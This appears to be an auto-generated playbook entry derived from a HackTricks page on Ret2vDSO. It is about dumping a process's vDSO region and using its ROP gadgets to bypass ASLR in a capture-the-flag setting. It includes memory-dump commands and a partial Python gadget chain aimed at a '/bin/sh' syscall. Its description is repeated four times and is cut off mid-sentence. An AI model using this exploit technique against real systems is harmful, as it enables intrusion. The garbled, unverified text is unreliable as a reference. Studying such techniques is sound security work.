# Ret2vDSO

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-881EE3802F11A3D7`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/rop-return-oriented-programing/ret2vdso.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/ret2vdso.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

There might be gadgets in the vDSO region, which is used to change from user mode to kernel mode. In these type of challenges, usually a kernel image is provided to dump the vDSO region. Following the example from https://7rocky.github.io/en/ctf/other/htb-cyber-apocalypse/maze-of-mist/ it's possible to see how it was possible to dump the vdso section and move it to the host with: ROP gadgets found: {% hint style="danger" %} Note therefore how it might be possible to bypass ASLR abusing the vdso if the kernel is compiled with CONFIG\_COMPAT\_VDSO as the vdso address won't be randomized: https://vigilance.fr/vulnerability/Linux-kernel-bypassing-ASLR-via-VDSO-11639 {% endhint %}

## Concept

There might be gadgets in the vDSO region, which is used to change from user mode to kernel mode. In these type of challenges, usually a kernel image is provided to dump the vDSO region. Following the example from https://7rocky.github.io/en/ctf/other/htb-cyber-apocalypse/maze-of-mist/ it's possible to see how it was possible to dump the vdso section and move it to the host with: ROP gadgets found: {% hint style="danger" %} Note therefore how it might be possible to bypass ASLR abusing the vdso if the kernel is compiled with CONFIG\_COMPAT\_VDSO as the vdso address won't be randomized: https://vigilance.fr/vulnerability/Linux-kernel-bypassing-ASLR-via-VDSO-11639 {% endhint %}

## Objective

Reproduce the documented solution for Ret2vDSO and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- Basic Information (command 2)

## Tools

python, file

## Phases

### analysis: Basic Information

There might be gadgets in the vDSO region, which is used to change from user mode to kernel mode. In these type of challenges, usually a kernel image is provided to dump the vDSO region. Following the example from https://7rocky.github.io/en/ctf/other/htb-cyber-apocalypse/maze-of-mist/ it's possible to see how it was possible to dump the vdso section and move it to the host with: ROP gadgets found: {% hint style="danger" %} Note therefore how it might be possible to bypass ASLR abusing the vdso

```bash
# Find addresses
cat /proc/76/maps
08048000-08049000 r--p 00000000 00:02 317                                /target
08049000-0804a000 r-xp 00001000 00:02 317                                /target
0804a000-0804b000 rw-p 00002000 00:02 317                                /target
f7ff8000-f7ffc000 r--p 00000000 00:00 0                                  [vvar]
f7ffc000-f7ffe000 r-xp 00000000 00:00 0                                  [vdso]
fffdd000-ffffe000 rw-p 00000000 00:00 0                                  [stack]

# Dump it
dd if=/proc/76/mem of=vdso bs=1 skip=$((0xf7ffc000)) count=$((0x2000))
8192+0 records in
8192+0 records out
8192 bytes (8.0KB) copied, 0.901154 seconds, 8.9KB/s

# Compress and leak it
gzip vdso
base64 vdso.gz

# Decompress and check of gadgets
echo '' | base64 -d | gzip -d - > vdso
file vdso
ROPgadget --binary vdso | grep 'int 0x80'
```

### analysis: Basic Information (command 2)

There might be gadgets in the vDSO region, which is used to change from user mode to kernel mode. In these type of challenges, usually a kernel image is provided to dump the vDSO region. Following the example from https://7rocky.github.io/en/ctf/other/htb-cyber-apocalypse/maze-of-mist/ it's possible to see how it was possible to dump the vdso section and move it to the host with: ROP gadgets found: {% hint style="danger" %} Note therefore how it might be possible to bypass ASLR abusing the vdso

```python
vdso_addr = 0xf7ffc000

int_0x80_xor_eax_eax_ret_addr = 0x8049010
bin_sh_addr = 0x804a800

# 0x0000057a : pop edx ; pop ecx ; ret
pop_edx_pop_ecx_ret_addr = vdso_addr + 0x57a

# 0x00000cca : mov dword ptr [edx], ecx ; add esp, 0x34 ; pop ebx ; pop esi ; pop edi ; pop ebp ; ret  
mov_dword_ptr_edx_ecx_ret_addr = vdso_addr + 0xcca

# 0x00000ccb : or al, byte ptr [ebx + 0x5e5b34c4] ; pop edi ; pop ebp ; ret
or_al_byte_ptr_ebx_pop_edi_pop_ebp_ret_addr = vdso_addr + 0xccb

# 0x0000015cd : pop ebx ; pop esi ; pop ebp ; ret
pop_ebx_pop_esi_pop_ebp_ret = vdso_addr + 0x15cd
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/rop-return-oriented-programing/ret2vdso.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/ret2vdso.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
